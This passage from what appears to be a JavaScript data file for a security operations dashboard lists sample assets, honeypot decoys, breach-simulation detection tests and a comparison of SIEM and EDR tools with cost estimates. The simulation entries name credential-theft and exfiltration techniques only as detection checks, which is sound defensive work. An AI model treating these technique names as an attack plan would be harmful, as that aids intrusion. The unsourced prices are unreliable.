    { hostname: "SRV-PROD-02", ip: "10.240.14.22", os: "Ubuntu 24.04 LTS", criticality: "Tier-0 (Crown Jewel)", edr: "Defender for Linux", cmdb: "Synced (1h ago)", retention: "180d Hot", gaps: ["Linux Config Hardening Needed"] },
    { hostname: "WS-041.PROD.LAN", ip: "10.240.12.84", os: "Windows 11 Enterprise", criticality: "Tier-1 (Finance)", edr: "CrowdStrike Falcon", cmdb: "Synced (4h ago)", retention: "180d Hot", gaps: [] },
    { hostname: "HR-WS-042", ip: "10.0.4.12", os: "Windows 11 Enterprise", criticality: "Tier-2 (HR)", edr: "SentinelOne Singularity", cmdb: "Synced (6h ago)", retention: "180d Hot", gaps: [] },
    { hostname: "USER-LAP-88", ip: "192.168.42.105", os: "macOS 15 Sequoia", criticality: "Tier-2 (Remote)", edr: "SentinelOne macOS", cmdb: "Synced (12h ago)", retention: "180d Hot", gaps: ["Encrypted Payload (TLS 1.3)"] },
    { hostname: "10.0.4.19-PLC", ip: "10.0.4.19", os: "VxWorks / OT Embedded", criticality: "Tier-1 (OT Plant)", edr: "None (Agentless)", cmdb: "Stale (47d old)", gaps: ["No EDR Agent", "Stale CMDB"] },
    { hostname: "DMZ-FW-01", ip: "10.10.1.1", os: "Firewall OS (Appliance)", criticality: "Tier-0 (Perimeter)", edr: "None (Network Appliance)", cmdb: "Synced (1d ago)", retention: "365d Archive", gaps: ["No EDR Agent"] }
  ],

  honeypots: [
    { id: "DEC-01", name: "canary-ssh-dmz-01", ip: "10.0.4.250", lure: "Fake Backup SSH Server (svc_backup)", hits24h: 3, lastTrigger: "15:24:50 UTC (from 10.10.100.45)", status: "TRIGGERED" },
    { id: "DEC-02", name: "canary-smb-hrshare", ip: "10.0.4.251", lure: "Payroll_2026_Passwords.xlsx SMB Canary", hits24h: 0, lastTrigger: "None (Armed)", status: "ARMED" },
    { id: "DEC-03", name: "canary-sql-prod-ro", ip: "10.240.14.250", lure: "Fake MSSQL Listener (port 1433)", hits24h: 1, lastTrigger: "11:04:12 UTC (Port Probe)", status: "TRIGGERED" },
    { id: "DEC-04", name: "canary-ad-kerb-spn", ip: "10.0.1.250", lure: "Fake Kerberoastable SPN Account", hits24h: 0, lastTrigger: "None (Armed)", status: "ARMED" }
  ],

  basSimulations: [
    { id: "BAS-01", mitre: "T1003.001", name: "LSASS Memory Dump (ProcDump Technique)", engines: "Falcon + Splunk ES", lastRun: "2h ago", expectedAlert: true, fired: true, latencySec: 4, note: "Verified firing cleanly" },
    { id: "BAS-02", mitre: "T1059.001", name: "Encoded PowerShell Stager Bypass", engines: "Defender XDR + Sentinel", lastRun: "Not tested in 30d", expectedAlert: true, fired: false, latencySec: 0, note: "Untested Rule — Requires KQL tuning" },
    { id: "BAS-03", mitre: "T1558.003", name: "RC4 Kerberoasting TGS-REQ", engines: "Suricata + Elastic EQL", lastRun: "4h ago", expectedAlert: true, fired: true, latencySec: 6, note: "Verified firing via Zeek + Elastic" },
    { id: "BAS-04", mitre: "T1041", name: "TLS 1.3 Covert C2 Exfiltration", engines: "Corelight NDR + JA4", lastRun: "1d ago", expectedAlert: true, fired: true, latencySec: 11, note: "Metadata-only detection (Payload blind spot)" },
    { id: "BAS-05", mitre: "T1021.004", name: "Agentless OT Lateral SSH Pivot", engines: "Deception Honeypot + Zeek", lastRun: "6h ago", expectedAlert: true, fired: true, latencySec: 2, note: "Covered by Canary SSH Decoy" }
  ],

  stackMatrix: [
    {
      category: "1. SIEM (Log Collection, Correlation & Detection)",
      tools: "Splunk ES (SPL, CIM, Talos) · Microsoft Sentinel (KQL, Fusion, Entra/M365) · Google SecOps (YARA-L, UDM, 12m Hot) · IBM QRadar (AQL, EPS) · Elastic Security (ES|QL/EQL) · Wazuh (Open-Source FIM)",
      layout: "Modular KPI grids, split-pane query + results, time-series charts, MITRE ATT&CK heatmaps",
      reporting: "Scheduled PDF/CSV/HTML digests, ISO 27001 / PCI-DSS / GDPR workbooks, saved searches, BI webhooks",
      mainGap: "GB/day cost spikes, 90d default retention trap, steep YARA-L/parser tuning, no raw PCAP/memory forensics",
      coveredBy: "HJ Local Query Studio + 180d CERT-In Retention Meter + NDR (PCAP) + EDR"
    },
    {
      category: "2. EDR / XDR (Endpoint Visibility & Response)",
      tools: "CrowdStrike Falcon · Microsoft Defender XDR · SentinelOne Singularity (On-agent Storyline) · Palo Alto Cortex XDR",
      layout: "Parent-child process trees, chronological Storyline timelines, fleet health/coverage cards",
      reporting: "CSV/JSON telemetry exports, posture & exposure briefs, compliance/audit snapshots",
      mainGap: "Short default retention (14d/30d/90d vs 180d), weaker Linux/macOS defaults, OT/IoT agentless blind spots",
      coveredBy: "HJ Attack Storyline + SIEM 180d archive + Deception/NDR for agentless OT/IoT"
    },
    {
      category: "3. SOAR & Case Management (Automation & IR)",
      tools: "Palo Alto Cortex XSOAR · Splunk SOAR · TheHive + Cortex · ServiceNow SecOps / Jira",
      layout: "Kanban/queue boards, visual trigger-enrich-approval playbook canvas, war-room timeline",
      reporting: "Post-mortem PDF/HTML/DOCX, MTTA/MTTR SLA dashboards, audit trails",
      mainGap: "Zero native detection, playbook drift on API/schema changes, ITSM tools lack IOC enrichment & attack graphs",
      coveredBy: "HJ Playbook Drift Monitor + Mandatory Decision Log + Integrated Attack Graph"
    },
    {
      category: "4. Network / NDR & Packet Forensics",
      tools: "Wireshark & tcpdump · Zeek & Suricata · Security Onion (Free) · Corelight / Vectra / ExtraHop",
      layout: "Split hex + packet-tree + stream panes, flow tables, top-talker/subnet maps",
      reporting: "PCAP / JSON / NDJSON dumps, DNS/TLS JA3/JA4 summaries, anomaly trend reports",
      mainGap: "TLS 1.3 / encrypted DNS blindness, lacks endpoint PID/user context, full PCAP storage cost",
      coveredBy: "HJ 3-Pane Packet Inspector + EDR PID Correlation + Encrypted Payload Blind-Spot Badges"
    },
    {
      category: "5. Threat Intelligence & Vulnerability Management",
      tools: "OpenCTI / MISP (STIX/TAXII) · Tenable Nessus · Qualys · OpenVAS",
      layout: "Knowledge-graph nodes, ATT&CK matrices, severity treemaps, prioritized asset tables",
      reporting: "STIX/CSV IOC feeds, executive risk scorecards, patch-aging & remediation PDFs",
      mainGap: "No active blocking/isolation, ephemeral container & offline laptop scan gaps, stale IOC noise",
      coveredBy: "HJ Automated IOC Decay Filter + Active EDR/SOAR Containment + CMDB Asset Sync"
    }
  ],

  siemRetentionBenchmarks: [
    { vendor: "Splunk ES (Cisco)", model: "GB/day Ingest + Workload", defaultHotDays: 90, estMonthlyPerTbDay: "$6,800", note: "Splunk Free lacks alerting & user auth (500 MB/day cap)" },
    { vendor: "Microsoft Sentinel", model: "GB/day Analytics + Restore", defaultHotDays: 90, estMonthlyPerTbDay: "$5,400", note: "Extra archive restore cost beyond 90d unless configured" },
    { vendor: "Google SecOps", model: "Flat / Seat + 12m Hot Default", defaultHotDays: 365, estMonthlyPerTbDay: "$4,900", note: "Steep YARA-L & UDM parser onboarding curve" },
    { vendor: "IBM QRadar SIEM", model: "EPS (Events Per Second) Sizing", defaultHotDays: 180, estMonthlyPerTbDay: "$5,900", note: "Strong regulated/on-prem hybrid stability; EPS burst caps" },
    { vendor: "Elastic Security", model: "Compute + Storage Nodes", defaultHotDays: 180, estMonthlyPerTbDay: "$2,300", note: "Free Basic tier restricts editing prebuilt detection rules" },
    { vendor: "Wazuh (Open-Source)", model: "Self-Hosted Indexer Sizing", defaultHotDays: 180, estMonthlyPerTbDay: "$650 (Infra)", note: "Zero license fee; you manage indexer scaling & no vendor SLA" }
  ]
};
